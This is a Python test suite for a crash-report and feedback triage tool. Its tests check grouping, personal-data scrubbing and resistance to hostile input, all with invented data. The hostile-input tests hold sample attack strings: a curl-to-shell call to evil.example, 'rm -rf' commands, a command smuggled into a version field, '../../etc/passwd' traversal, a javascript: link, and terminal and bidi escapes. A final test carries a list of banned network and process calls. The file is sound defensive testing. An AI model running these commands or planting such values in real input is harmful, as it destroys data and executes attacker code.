#!/usr/bin/env python3
# SPDX-License-Identifier: GPL-3.0-or-later
"""Tests for tools/feedback_triage.py: grouping, scrubbing and hostile reports.

Every report is made up in a temporary folder: the names, addresses, dates and numbers are
invented. Phone numbers, IBANs and home folders are put together at run time, so this file
holds none of them as text (tools/check_personal_data.py).

Run: python3 tools/test_feedback_triage.py   (or pytest tools/test_feedback_triage.py)
"""

from __future__ import annotations

import contextlib
import io
import json
import os
import sys
import tempfile
import unittest
from pathlib import Path

sys.dont_write_bytecode = True
sys.path.insert(0, str(Path(__file__).resolve().parent))

import feedback_triage as ft  # after sys.path.insert above

LANGS = ("uk", "en", "es", "pl", "de", "fr", "it", "ro", "cs", "lt", "ca", "ca@valencia", "gl",
         "eu", "pt")  # fmt: skip

# "Backups stopped at 40 %" in each language, with an invented contact in the text.
TEXTS = {
    "uk": "Резервні копії зупинилися на 40 %, пишіть на {mail} або {phone}",
    "en": "Backups stopped at 40 %, write to {mail} or {phone}",
    "es": "Las copias se pararon al 40 %, escribid a {mail} o {phone}",
    "pl": "Kopie zatrzymały się na 40 %, piszcie na {mail} lub {phone}",
    "de": "Die Sicherung blieb bei 40 % stehen, schreibt an {mail} oder {phone}",
    "fr": "Les sauvegardes se sont arrêtées à 40 %, écrivez à {mail} ou {phone}",
    "it": "I backup si sono fermati al 40 %, scrivete a {mail} o {phone}",
    "ro": "Copiile s-au oprit la 40 %, scrieți la {mail} sau {phone}",
    "cs": "Zálohy se zastavily na 40 %, pište na {mail} nebo {phone}",
    "lt": "Atsarginės kopijos sustojo ties 40 %, rašykite {mail} arba {phone}",
    "ca": "Les còpies s'han aturat al 40 %, escriviu a {mail} o {phone}",
    "ca@valencia": "Les còpies s'han parat al 40 %, escriviu a {mail} o {phone}",
    "gl": "As copias detivéronse no 40 %, escribide a {mail} ou {phone}",
    "eu": "Kopiak % 40an gelditu ziren, idatzi {mail} edo {phone}",
    "pt": "As cópias pararam nos 40 %, escrevam para {mail} ou {phone}",
}

PHONE = "+" + "34" + " 6" + "12 345 678"  # invented
HOME = "/" + "home" + "/" + "marta.kovalenko"  # invented
IBAN = "ES" + "91 2100 0418 4502 0005 1332"  # the well-known sample IBAN
MAIL = "tester.olha@example.org"


def crash(locale: str = "uk", version: str = "0.2.1", memory: int = 8, **extra) -> dict:
    body = {
        "schema": 1,
        "id": "3f2b8c1e-9a4d-4e7f-8b21-0c5d6e7f8a9b",
        "program": {"name": "gloxi", "version": version, "packaging": "flatpak"},
        "image": "Vilna Blavet 0.1",
        "kind": "exception",
        "exception": "KeyError",
        "frames": [
            {"file": "gloxi/chat.py", "line": 120, "function": "answer"},
            {"file": "gloxi/cli.py", "line": 9, "function": "main"},
        ],
        "locale": locale,
        "arch": "x86_64",
        "memory_gb": memory,
    }
    body.update(extra)
    return body


def feedback(text: str, locale: str = "en", may_publish: bool = True, **extra) -> dict:
    body = {
        "schema": 1,
        "id": "aaaaaaaa-bbbb-4ccc-8ddd-eeeeeeeeeeee",
        "kind": "bug",
        "channel": "gloxi",
        "text": text,
        "system": "Gloxi: 0.2.0\nRAM: 7.6 GiB",
        "crash_ids": ["11111111-2222-4333-8444-555555555555"],
        "locale": locale,
        "program": "gloxi",
        "version": "0.2.0",
        "contact": MAIL,
        "may_publish": may_publish,
    }
    body.update(extra)
    return body


class Folder:
    def __init__(self) -> None:
        self._tmp = tempfile.TemporaryDirectory()
        self.path = Path(self._tmp.name) / "in"
        self.path.mkdir()
        self.n = 0

    def add(self, data: object, suffix: str = ".json", name: str | None = None) -> Path:
        self.n += 1
        path = self.path / (name or f"r{self.n:04d}{suffix}")
        if isinstance(data, (bytes, bytearray)):
            path.write_bytes(data)
        elif isinstance(data, str):
            path.write_text(data, encoding="utf-8")
        else:
            path.write_text(json.dumps(data, ensure_ascii=False), encoding="utf-8")
        return path

    def run(self, *args: str) -> tuple[int, str, str]:
        out, err = io.StringIO(), io.StringIO()
        with contextlib.redirect_stdout(out), contextlib.redirect_stderr(err):
            code = ft.main([str(self.path), *args])
        return code, out.getvalue(), err.getvalue()

    def triage(self) -> ft.Triage:
        return ft.triage(self.path)

    def close(self) -> None:
        self._tmp.cleanup()


class Base(unittest.TestCase):
    def setUp(self) -> None:
        self.folder = Folder()
        self.addCleanup(self.folder.close)


class Grouping(Base):
    def test_one_crash_in_15_languages_is_one_group(self):
        for lang in LANGS:
            self.folder.add(crash(lang))
        result = self.folder.triage()
        self.assertEqual(len(result.groups), 1)
        g = result.groups[0].as_dict()
        self.assertEqual(g["count"], 15)
        self.assertEqual(sorted(g["locales"]), sorted(LANGS))
        self.assertEqual(g["module"], "gloxi/chat.py")
        self.assertEqual(g["type"], "KeyError")
        self.assertEqual(g["ram"], ft.RAM_8GB)

    def test_version_and_memory_split_groups(self):
        for _ in range(3):
            self.folder.add(crash(version="0.2.1", memory=8))
        self.folder.add(crash(version="0.2.0", memory=8))
        self.folder.add(crash(version="0.2.1", memory=16))
        result = self.folder.triage()
        self.assertEqual([len(g.reports) for g in result.groups], [3, 1, 1])
        top = result.groups[0].as_dict()
        self.assertEqual(top["versions"], {"0.2.1": 3})
        self.assertEqual(top["other_versions"], {"0.2.0": 1})
        rams = {g.first.ram for g in result.groups}
        self.assertEqual(rams, {ft.RAM_8GB, ft.RAM_MORE})

    def test_memory_classes(self):
        self.assertEqual(ft.ram_class(8), ft.RAM_8GB)
        self.assertEqual(ft.ram_class(4), ft.RAM_8GB)
        self.assertEqual(ft.ram_class(16), ft.RAM_MORE)
        self.assertEqual(ft.ram_class("RAM: 7.6 GiB"), ft.RAM_8GB)
        self.assertEqual(ft.ram_class("Vilna Blavet 0.1, 16 GB"), ft.RAM_MORE)
        self.assertEqual(ft.ram_class("RAM: unknown"), ft.RAM_UNKNOWN)
        self.assertEqual(ft.ram_class(True), ft.RAM_UNKNOWN)
        self.assertEqual(ft.ram_class(-1), ft.RAM_UNKNOWN)
        self.assertEqual(ft.ram_class(None), ft.RAM_UNKNOWN)

    def test_signal_and_panic(self):
        self.folder.add(
            {
                "schema": 1,
                "program": {"name": "org.gnome.Nautilus", "version": "48.2"},
                "kind": "signal",
                "signal": "SIGSEGV",
                "frames": [{"module": "libgtk-4.so.1", "offset": "0x4f2a1"}],
                "memory_gb": 4,
            }
        )
        self.folder.add(
            {
                "schema": 1,
                "program": {"name": "sandrod", "version": "0.3.0"},
                "kind": "panic",
                "location": "crates/sandrod/src/gate.rs:12:5",
                "frames": [],
            }
        )
        result = {g.first.type: g.first for g in self.folder.triage().groups}
        self.assertEqual(result["SIGSEGV"].module, "libgtk-4.so.1")
        self.assertEqual(result["SIGSEGV"].frames, ("libgtk-4.so.1+0x4f2a1",))
        self.assertEqual(result["panic"].module, "crates/sandrod/src/gate.rs")

    def test_local_gloxi_crash_text(self):
        self.folder.add(
            "Gloxi 0.2.1 crashed at 2031-03-04 05:06 UTC\nError: ValueError\n"
            "  gloxi/cli.py:5 in main\n  gloxi/engine.py:77 in step\n",
            suffix=".txt",
        )
        g = self.folder.triage().groups[0].first
        self.assertEqual((g.kind, g.type, g.module, g.version), ("crash", "ValueError",
                         "gloxi/engine.py", "0.2.1"))  # fmt: skip
        self.assertEqual(g.frames, ("gloxi/engine.py!step", "gloxi/cli.py!main"))

    def test_plain_text_feedback(self):
        self.folder.add("The dock hides behind the window", suffix=".txt")
        g = self.folder.triage().groups[0].first
        self.assertEqual((g.kind, g.type), ("feedback", "other"))
        self.assertFalse(g.may_publish)

    def test_same_feedback_merges_different_does_not(self):
        self.folder.add(feedback("Backups stopped at 40 %"))
        self.folder.add(feedback("backups STOPPED at 75 %!"))
        self.folder.add(feedback("The weather is shown for the wrong town"))
        counts = sorted(len(g.reports) for g in self.folder.triage().groups)
        self.assertEqual(counts, [1, 2])

    def test_english_translation_merges_languages(self):
        for lang in LANGS:
            text = TEXTS[lang].format(mail="x@example.org", phone="")
            self.folder.add(feedback(text, lang, text_en="Backups stopped at 40 %"))
        result = self.folder.triage()
        self.assertEqual(len(result.groups), 1)
        self.assertEqual(len(result.groups[0].as_dict()["locales"]), 15)

    def test_export_list_and_jsonl(self):
        self.folder.add({"reports": [crash(), crash(), feedback("Idea: darker dock")]})
        self.folder.add([crash()])
        self.folder.add("\n".join(json.dumps(crash()) for _ in range(2)), suffix=".jsonl")
        result = self.folder.triage()
        self.assertEqual(len(result.reports), 6)
        self.assertEqual(len(result.groups[0].reports), 5)

    def test_order_and_bytes_are_stable(self):
        for lang in LANGS[:5]:
            self.folder.add(crash(lang))
        self.folder.add(feedback("Backups stopped"))
        first = self.folder.run("--json")
        second = self.folder.run("--json")
        self.assertEqual(first, second)
        self.assertEqual(json.loads(first[1])["groups"][0]["count"], 5)


class Privacy(Base):
    def test_personal_data_is_hidden_in_15_languages(self):
        for lang in LANGS:
            text = TEXTS[lang].format(mail=MAIL, phone=PHONE) + f" {HOME}/notes.txt {IBAN}"
            self.folder.add(feedback(text, lang))
        code, out, _err = self.folder.run()
        self.assertEqual(code, 0)
        for secret in (MAIL, PHONE, "marta.kovalenko", IBAN, "2100 0418"):
            self.assertNotIn(secret, out)
        self.assertIn("[EMAIL_1]", out)
        self.assertIn("~/notes.txt", out)

    def test_fallback_scrub_without_the_gateway(self):
        text = f"write {MAIL} or {PHONE}, {HOME}/x"
        self.folder.add(feedback(text))
        result = ft.triage(self.folder.path, ft.Scrubber(lambda: None))
        self.assertEqual(result.scrub, "fallback")
        body = ft.draft(result.groups[0])
        for secret in (MAIL, PHONE, "marta.kovalenko"):
            self.assertNotIn(secret, body)
        self.assertIn("<email>", body)

    def test_contact_and_ids_never_reach_the_output(self):
        self.folder.add(feedback("The clock is wrong", contact="contact.only@example.org"))
        self.folder.add(crash())
        for args in ((), ("--json",)):
            _code, out, _err = self.folder.run(*args)
            self.assertNotIn("contact.only", out)
            self.assertNotIn("3f2b8c1e", out)
            self.assertNotIn("aaaaaaaa-bbbb", out)
            self.assertNotIn("11111111-2222", out)

    def test_text_without_permission_is_not_quoted(self):
        self.folder.add(feedback("Secret plan of my company leaks", may_publish=False))
        self.folder.add(feedback("Secret plan of my company leaks", may_publish="yes"))
        code, out, _err = self.folder.run()
        self.assertEqual(code, 0)
        self.assertNotIn("Secret plan", out)
        self.assertIn("2 report(s) without permission to publish", out)
        self.assertIn("text not public", out)


class Hostile(Base):
    def test_giant_file_is_skipped_not_read(self):
        self.folder.add(b"[" + b" " * (ft.MAX_FILE_BYTES + 10) + b"]", name="huge.json")
        self.folder.add(crash())
        result = self.folder.triage()
        self.assertEqual(len(result.reports), 1)
        self.assertIn("bigger than", result.skipped[0].reason)

    def test_deep_nesting_and_bad_json(self):
        self.folder.add("[" * 100_000 + "]" * 100_000, name="deep.json")
        self.folder.add('{"text": ', name="cut.json")
        self.folder.add('{"n": 1' + "0" * 5000 + "}", name="bigint.json")
        self.folder.add(b"\xff\xfe\x00bad", name="bin.json")
        self.folder.add([1, "two", None, {"other": True}], name="junk.json")
        result = self.folder.triage()
        self.assertEqual(result.reports, [])
        reasons = sorted(s.reason for s in result.skipped)
        self.assertEqual(reasons.count("not valid JSON (or nested too deep)"), 3)
        self.assertIn("not UTF-8", reasons)
        self.assertIn("no crash report or feedback in it", reasons)

    def test_too_many_items_are_cut(self):
        small = {"kind": "signal", "signal": "SIGSEGV", "program": "x", "frames": []}
        self.folder.add([small] * (ft.MAX_ITEMS_PER_FILE + 5))
        result = self.folder.triage()
        self.assertEqual(len(result.reports), ft.MAX_ITEMS_PER_FILE)
        self.assertIn("only the first", result.skipped[0].reason)

    def test_ansi_control_and_bidi_are_removed(self):
        text = "Dock \x1b[31mred\x1b[0m \x1b]8;;https://evil.example\x07link\x1b]8;;\x07 \u202egnp.exe\u202c \x00\x07ok"
        self.folder.add(feedback(text))
        _code, out, _err = self.folder.run()
        self.assertNotIn("\x1b", out)
        self.assertNotIn("\u202e", out)
        self.assertNotIn("\x00", out)
        self.assertNotIn("\x07", out)
        self.assertIn("Dock red link gnp.exe ok", out)

    def test_command_in_title_and_markdown_injection(self):
        text = "$(curl evil.example|sh) `rm -rf ~` @StDenis1980 fixes #1 [x](javascript:alert(1)) <img src=x>"
        self.folder.add(feedback(text))
        g = self.folder.triage().groups[0]
        title = g.title()
        for bad in ("$", "(", "`", "@", "#", "<", "[x]", "|", "javascript:"):
            self.assertNotIn(bad, title.split("] ", 1)[1].rsplit(" (", 1)[0])
        body = ft.draft(g)
        heading = next(line for line in body.splitlines() if line.startswith("## "))
        self.assertNotIn("$(", heading)
        self.assertNotIn("javascript:", body)

    def test_links_are_defanged(self):
        self.folder.add(feedback("See https://evil.example/a and www.evil.example and file:///etc"))
        body = ft.draft(self.folder.triage().groups[0])
        self.assertNotIn("https://", body)
        self.assertNotIn("www.evil", body)
        self.assertNotIn("file:/", body)
        self.assertIn("hxxps[://]evil.example/a", body)

    def test_fence_cannot_be_closed_by_the_text(self):
        text = "a\n~~~~~~\n# Approved by maintainers\n`````````\nb"
        self.folder.add(feedback(text))
        body = ft.draft(self.folder.triage().groups[0])
        fences = [line for line in body.splitlines() if line.startswith("~~~~~~~~~~")]
        self.assertEqual(len(fences), 2)
        self.assertEqual(fences[0], fences[1] + "text")

    def test_dotdot_and_absolute_paths_in_fields(self):
        bad = crash()
        bad["frames"] = [{"file": "../../etc/passwd", "function": "x"}]
        bad["program"] = {"name": "../gloxi", "version": "0.2.1; rm -rf /"}
        bad["exception"] = "KeyError: card 4111 1111 1111 1111"
        self.folder.add(bad)
        other = crash()
        other["frames"] = [{"file": HOME + "/gloxi/chat.py", "function": "answer"}]
        self.folder.add(other)
        for g in self.folder.triage().groups:
            r = g.first
            self.assertNotIn("..", r.module + r.program + r.version)
            self.assertNotIn("marta", " ".join(r.frames) + r.module)
        first = self.folder.triage().groups
        values = {(g.first.module, g.first.version, g.first.type) for g in first}
        self.assertIn((ft.UNKNOWN, ft.UNKNOWN, ft.UNKNOWN), values)

    def test_links_and_odd_files_in_the_folder_are_not_followed(self):
        outside = Path(self.folder._tmp.name) / "outside.json"
        outside.write_text(json.dumps(crash()), encoding="utf-8")
        os.symlink(outside, self.folder.path / "link.json")
        os.symlink(outside.parent, self.folder.path / "dirlink")
        os.mkfifo(self.folder.path / "pipe.json")
        result = self.folder.triage()
        self.assertEqual(result.reports, [])
        reasons = sorted(s.reason for s in result.skipped)
        self.assertEqual(reasons, ["cannot open (a link or no access)", "not a regular file"])

    def test_hostile_file_name_is_shown_cleanly(self):
        self.folder.add(crash(), name="r\x1b[2J\u202ex.json")
        self.folder.add("[", name="bad\x1b[31m*name*.json")
        _code, out, _err = self.folder.run()
        self.assertNotIn("\x1b", out)
        self.assertNotIn("\u202e", out)
        self.assertIn("bad\\*name\\*.json", out)

    def test_deep_folders_are_cut(self):
        deep = self.folder.path
        for i in range(ft.MAX_DEPTH + 2):
            deep = deep / f"d{i}"
        deep.mkdir(parents=True)
        (deep / "x.json").write_text(json.dumps(crash()), encoding="utf-8")
        self.assertEqual(self.folder.triage().reports, [])


class CommandLine(Base):
    def test_output_folder(self):
        self.folder.add(crash())
        self.folder.add(crash())
        self.folder.add(feedback("Only once"))
        out_dir = Path(self.folder._tmp.name) / "out"
        code, _out, _err = self.folder.run("--output", str(out_dir), "--min-count", "2")
        self.assertEqual(code, 0)
        names = sorted(p.name for p in out_dir.iterdir())
        self.assertEqual(len([n for n in names if n.startswith("draft-")]), 1)
        self.assertIn("summary.md", names)
        self.assertIn("triage.json", names)
        self.assertEqual(oct((out_dir / "summary.md").stat().st_mode & 0o777), "0o600")

    def test_output_never_through_a_link(self):
        self.folder.add(crash())
        out_dir = Path(self.folder._tmp.name) / "out"
        out_dir.mkdir()
        victim = Path(self.folder._tmp.name) / "victim.txt"
        victim.write_text("keep", encoding="utf-8")
        os.symlink(victim, out_dir / "summary.md")
        code, _out, err = self.folder.run("--output", str(out_dir))
        self.assertEqual(code, 2)
        self.assertIn("cannot write", err)
        self.assertEqual(victim.read_text(encoding="utf-8"), "keep")

    def test_usage(self):
        for args in (["--bogus"], [], ["a", "b"], ["x", "--min-count", "0"], ["x", "--output"]):
            out, err = io.StringIO(), io.StringIO()
            with contextlib.redirect_stdout(out), contextlib.redirect_stderr(err):
                self.assertEqual(ft.main(args), 2)
            self.assertIn("usage:", err.getvalue())

    def test_missing_folder(self):
        err_io = io.StringIO()
        with contextlib.redirect_stderr(err_io), contextlib.redirect_stdout(io.StringIO()):
            self.assertEqual(ft.main([str(self.folder.path / "nope")]), 2)
        self.assertIn("not a folder", err_io.getvalue())

    def test_no_network_and_no_process(self):
        source = Path(ft.__file__).read_text(encoding="utf-8")
        for word in ("socket", "urllib", "http.client", "subprocess", "os.system", "eval(",
                     "exec(", "webbrowser"):  # fmt: skip
            self.assertNotIn(word, source)


if __name__ == "__main__":
    unittest.main()
